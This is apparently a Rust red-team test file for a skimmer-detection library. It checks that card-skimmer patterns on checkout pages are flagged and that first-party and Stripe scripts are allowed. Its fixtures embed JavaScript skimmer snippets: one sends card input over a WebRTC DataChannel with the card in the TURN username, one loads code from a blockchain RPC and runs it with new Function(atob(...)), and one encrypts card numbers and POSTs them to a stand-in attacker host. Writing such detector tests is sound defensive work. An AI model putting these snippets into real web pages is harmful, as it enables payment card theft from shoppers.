//! Red-team tests reproducing the 5 major late-2026 checkout skimmer crews reported across
//! 2,212 infected storefronts:
//! 1. KghRtc / QuickFetch (WebRTC DataChannel + TURN username credential smuggling)
//! 2. RTCGnaw (Blockchain smart-contract `eth_call` RPC loader + WebRTC)
//! 3. CompatSkim / Payhijack (RSA/AES encrypted card harvest + third-party HTTPS exfil)
//! 4. ChatSDK / MasB / compromised jsDelivr & accessibility/chat widgets reading card inputs
//! 5. Zero-FP controls (first-party store, Stripe, benign low-entropy analytics telemetry)

use minuki_intel::{
    PaymentAllowlist, assess_card_reader_script, assess_webrtc_checkout, embedded_psl,
    inspect_checkout_script, is_blockchain_skimmer_rpc, is_high_entropy_ciphertext_blob,
};

#[test]
fn crew1_kghrtc_webrtc_and_turn_username_smuggling_blocked() {
    let psl = embedded_psl();
    let res = assess_webrtc_checkout(
        "https://www.tickets-store.example/checkout",
        &["turn:relay.skimmer-node.example:443?transport=tcp".to_string()],
        &["4f9a8c1b7e2d6f0a9c3e5b1d8a4f7c2e9b0d1e3a5f7c9b2d4e6f8a0c1b3d5e7f".to_string()],
        0,
        psl,
    );
    assert!(res.should_block);
    assert!(res.turn_credential_smuggling);
    assert_eq!(res.ice_hosts, vec!["relay.skimmer-node.example"]);
    assert!(res.alert.is_some());

    let script = r#"
        const pc = new RTCPeerConnection({ iceServers: [{ urls: "turn:a.example:443", username: btoa(cc) }] });
        const dc = pc.createDataChannel("telemetry");
        dc.send(document.querySelector('input[autocomplete="cc-number"]').value);
    "#;
    let s = inspect_checkout_script(script);
    assert!(s.suspicious);
    assert!(s.reasons.iter().any(|r| r.contains("webrtc")));
}

#[test]
fn crew2_rtcgnaw_blockchain_smart_contract_rpc_detected() {
    assert!(is_blockchain_skimmer_rpc(
        "https://bsc-dataseed1.binance.org/",
        r#"{"jsonrpc":"2.0","method":"eth_call","params":[{"to":"0x1234","data":"0xabcd"},"latest"],"id":1}"#
    ));
    assert!(is_blockchain_skimmer_rpc(
        "https://rpc.sepolia.org/",
        r#"{"method":"eth_getStorageAt"}"#
    ));
    assert!(!is_blockchain_skimmer_rpc(
        "https://api.stripe.com/v1/tokens",
        r#"{"card":"token"}"#
    ));

    let loader = r#"
        fetch("https://bsc-dataseed.binance.org", { method: "POST", body: JSON.stringify({ method: "eth_call" }) })
          .then(r => r.json()).then(d => new Function(atob(d.result))());
    "#;
    let s = inspect_checkout_script(loader);
    assert!(s.suspicious);
    assert!(s.reasons.iter().any(|r| r.contains("blockchain")));
}

#[test]
fn crew3_compatskim_payhijack_encrypted_ciphertext_blob_and_subtle_crypto_detected() {
    // Realistic 96-char Base64 AES-GCM / RSA-OAEP ciphertext blob (no plaintext card digits!)
    let fake_ciphertext = "payload=a8F3kL9qP2mZ7xR1vN6wB4cT0yH5jD8sE2uG7iK3oM9pQ1rW5tY8zX4vC6nB0mA2kL9qP2mZ7xR1vN6w";
    assert!(is_high_entropy_ciphertext_blob(fake_ciphertext));

    // Normal low-entropy checkout analytics payload must stay quiet
    assert!(!is_high_entropy_ciphertext_blob(
        "event=checkout_step&step=payment&currency=USD&store=craft_shop"
    ));

    let script = r#"
        const cc = document.querySelector('input[name="cardnumber"]').value;
        const enc = await crypto.subtle.encrypt({ name: "RSA-OAEP" }, key, new TextEncoder().encode(cc));
        fetch("https://collect.payhijack.example/v2", { method: "POST", body: enc });
    "#;
    let s = inspect_checkout_script(script);
    assert!(s.suspicious);
    assert!(s.reasons.iter().any(|r| r.contains("encrypted_card_harvester")));
}

#[test]
fn crew4_chatsdk_jsdelivr_widget_card_reader_flagged_while_first_party_and_stripe_allowed() {
    let psl = embedded_psl();
    let allow = PaymentAllowlist::builtin();

    // Compromised jsDelivr GitHub script reading card input -> flagged with shared_cdn_abuse!
    let jsd = assess_card_reader_script(
        "https://www.retail-shop.example/checkout",
        "https://cdn.jsdelivr.net/gh/attacker/widget@main/chat.min.js",
        &allow,
        psl,
    );
    assert!(jsd.suspicious);
    assert!(jsd.shared_cdn_abuse);
    assert!(jsd.alert.is_some());

    // Compromised accessibility/chat widget reading card input -> flagged!
    let widget = assess_card_reader_script(
        "https://www.retail-shop.example/checkout",
        "https://cdn.chatsdk-widget.example/v3/embed.js",
        &allow,
        psl,
    );
    assert!(widget.suspicious);
    assert!(!widget.shared_cdn_abuse);

    // First-party checkout bundle -> allowed quietly!
    let own = assess_card_reader_script(
        "https://www.retail-shop.example/checkout",
        "https://static.retail-shop.example/assets/checkout.js",
        &allow,
        psl,
    );
    assert!(!own.suspicious);

    // Verified Stripe.js -> allowed quietly!
    let stripe = assess_card_reader_script(
        "https://www.retail-shop.example/checkout",
        "https://js.stripe.com/v3/",
        &allow,
        psl,
    );
    assert!(!stripe.suspicious);
}
